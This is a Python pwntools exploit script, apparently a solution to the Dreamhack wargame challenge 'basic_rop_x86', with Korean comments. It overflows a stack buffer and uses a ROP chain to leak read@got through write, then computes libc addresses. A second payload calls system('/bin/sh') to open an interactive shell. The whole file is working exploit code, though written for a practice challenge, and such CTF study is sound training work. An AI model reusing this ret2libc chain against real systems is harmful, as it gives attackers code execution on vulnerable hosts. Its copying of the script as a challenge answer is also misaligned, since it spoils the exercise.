#!/usr/bin/env python3
from pwn import *

LOCAL = True

if LOCAL:
    p = process("./basic_rop_x86")
else:
    p = remote("host3.dreamhack.games", 13458)

e = context.binary = ELF("./basic_rop_x86", checksec=False)
libc = ELF("./libc.so.6", checksec=False)
rop = ROP(e)

offset = 0x48
write_plt = e.plt["write"]
read_got = e.got["read"]
main = e.symbols["main"]

read_offset = libc.symbols["read"]
system_offset = libc.symbols["system"]
exit_offset = libc.symbols["exit"]
binsh_offset = next(libc.search(b"/bin/sh"))

# x86에서는 write가 반환한 뒤 남은 인자 세 칸을 정리해야 합니다.
cleanup_gadget = rop.find_gadget(
    ["pop esi", "pop edi", "pop ebp", "ret"]
).address

# Stage 1: write(1, read@got, 4) 후 main으로 복귀
payload = b"A" * offset
payload += p32(write_plt)
payload += p32(cleanup_gadget)
payload += p32(1)
payload += p32(read_got)
payload += p32(4)
payload += p32(main)

p.send(payload)
p.recvuntil(b"A" * 0x40)
read_addr = u32(p.recvn(4))

# leak = base + offset 공식을 적용합니다.
libc_base = read_addr - read_offset
system = libc_base + system_offset
exit = libc_base + exit_offset
binsh = libc_base + binsh_offset

success(f"read: {read_addr:#x}")
success(f"libc base: {libc_base:#x}")
success(f"system: {system:#x}")
success(f"/bin/sh: {binsh:#x}")

# Stage 2: system("/bin/sh")
payload = b"A" * offset
payload += p32(system)
payload += p32(exit)
payload += p32(binsh)

p.send(payload)
p.recvuntil(b"A" * 0x40)
p.interactive()